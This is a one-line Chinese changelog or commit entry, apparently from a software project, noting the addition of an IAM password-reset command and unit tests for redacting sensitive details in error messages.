- 增加 IAM 密码重置命令及错误脱敏单元测试。
